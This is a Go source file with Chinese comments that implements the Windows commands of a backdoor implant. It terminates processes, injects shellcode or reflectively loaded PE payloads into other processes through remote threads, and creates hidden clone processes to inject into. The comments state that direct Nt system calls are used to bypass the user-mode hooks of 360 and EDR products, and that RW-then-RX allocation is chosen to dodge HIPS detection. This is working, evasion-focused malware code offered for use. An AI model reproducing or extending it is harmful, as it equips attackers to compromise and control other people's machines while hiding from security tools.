//go:build windows

package main

// 本文件是 0xAA / 0xA3 / 0xB4 的 Windows 实现：
//   - 0xAA：打开进程（Nt 直接调用）→ TerminateProcess；
//   - 0xB4：打开进程 → 分配 RW 内存 → 写入 → 按节改保护 → 起远程线程；
//   - 0xA3：取模板映像 → CreateProcessW 挂起创建新进程 → 对新进程做同样的注入。
//
// 所有远程内存操作都走 inject_windows*.go 的封装：x64 上优先用 Nt 直接系统调用，
// 绕开 360/EDR 对 OpenProcess/VirtualAllocEx/WriteProcessMemory/CreateRemoteThread
// 的用户态挂钩；非 x64 退回 kernel32。
//
// x64 后门可注入 x64 与 WOW64 x86 目标；386 后门只注入 x86 目标。
// 其它 Windows 架构构建不声明/不执行该能力，如实回报不支持。

import (
	"fmt"
	"runtime"
	"syscall"
)

// processInjectSupported 返回本平台能否真正执行 0xA3/0xB4：windows/amd64 与
// windows/386。x64 可注入 x64/WOW64 x86；386 只注入 x86（载荷 PE 机器校验在
// 反射加载器内完成）。
func processInjectSupported() bool {
	return runtime.GOARCH == "amd64" || runtime.GOARCH == "386"
}

// terminateProcess 终止指定 PID（0xAA）。
//
// TerminateProcess 是异步的：不等目标退出，也不检查退出码；句柄立即关闭。
func terminateProcess(pid int) error {
	h, err := winOpenProcess(uint32(pid), ntAccessProcessTerminate|processQueryLimitedInfo)
	if err != nil {
		return fmt.Errorf("打开进程 %d 失败：%v", pid, err)
	}
	defer syscall.CloseHandle(h)
	if err := syscall.TerminateProcess(h, 1); err != nil {
		return fmt.Errorf("终止进程 %d 失败：%v", pid, err)
	}
	return nil
}

// injectShellcode 按 0xB4 的契约把载荷注入指定 PID 的地址空间。
//
// 载荷有两种形态：
//   - 新版监听器：windows/amd64 PE 映像（hex 解码后的 "MZ" 开头）→ 反射加载
//     （远程分配 RW → 修复重定位/导入表 → 按节改保护 → 从入口点起线程）；
//   - 旧版监听器：donut 生成的 PIC shellcode → 直接分配写入并起线程（兼容路径）。
func injectShellcode(pid int, payload []byte) error {
	if isPEPayload(payload) {
		return injectPEPayload(pid, payload)
	}
	h, err := winOpenProcess(uint32(pid),
		ntAccessProcessCreateThread|ntAccessProcessQueryInformation|
			ntAccessProcessVMOperation|ntAccessProcessVMWrite|ntAccessProcessVMRead)
	if err != nil {
		return fmt.Errorf("打开目标进程 %d 失败：%v", pid, err)
	}
	defer syscall.CloseHandle(h)
	return injectIntoHandle(h, payload)
}

// cloneAndInject 以模板进程的映像创建隐藏窗口新进程，并把载荷注入这个新进程（0xA3）。
//
// PE 载荷走反射加载；旧 donut shellcode 走「起进程 → 分配写入 → 远程线程」的
// 兼容路径。
func cloneAndInject(templatePID int, payload []byte) error {
	if isPEPayload(payload) {
		return cloneAndInjectPE(templatePID, payload)
	}
	imagePath, err := templateImagePath(templatePID)
	if err != nil {
		// 取不到完整路径时回落到 Toolhelp 快照里的映像基名：基名交给
		// CreateProcessW 会走默认搜索顺序，可能解析不到，但比整条克隆直接失败
		// 多一条路（与平台内置后门的取舍一致）。
		name, nameErr := templateImageName(uint32(templatePID))
		if nameErr != nil {
			return fmt.Errorf("获取模板进程映像失败：%v", err)
		}
		imagePath = name
	}
	child, err := spawnHiddenProcess(imagePath)
	if err != nil {
		return fmt.Errorf("创建克隆进程失败：%v", err)
	}
	defer syscall.CloseHandle(child)
	if err := injectIntoHandle(child, payload); err != nil {
		return fmt.Errorf("注入克隆进程失败：%v", err)
	}
	return nil
}

// injectIntoHandle 在已打开的进程句柄内完成分配 → 写入 → 改保护 → 起远程线程。
//
// 分配一律先 RW 再改 RX：RWX 远程分配是 HIPS 的高危特征。
func injectIntoHandle(processHandle syscall.Handle, shellcode []byte) error {
	if len(shellcode) == 0 {
		return fmt.Errorf("载荷为空")
	}
	addr, err := winAllocRemote(processHandle, uintptr(len(shellcode)), injPageReadWrite)
	if err != nil {
		return err
	}
	if err := winWriteRemote(processHandle, addr, shellcode); err != nil {
		return err
	}
	if _, err := winProtectRemote(processHandle, addr, uintptr(len(shellcode)), injPageExecuteRead); err != nil {
		return err
	}
	winFlushInstructionCache(processHandle)
	thread, err := winCreateRemoteThread(processHandle, addr)
	if err != nil {
		return err
	}
	// 线程句柄本进程不再使用；关闭它不影响远程线程继续执行。
	_ = syscall.CloseHandle(thread)
	// 远程内存不回收：远程线程可能尚未取码，释放会踩到已释放页。
	return nil
}
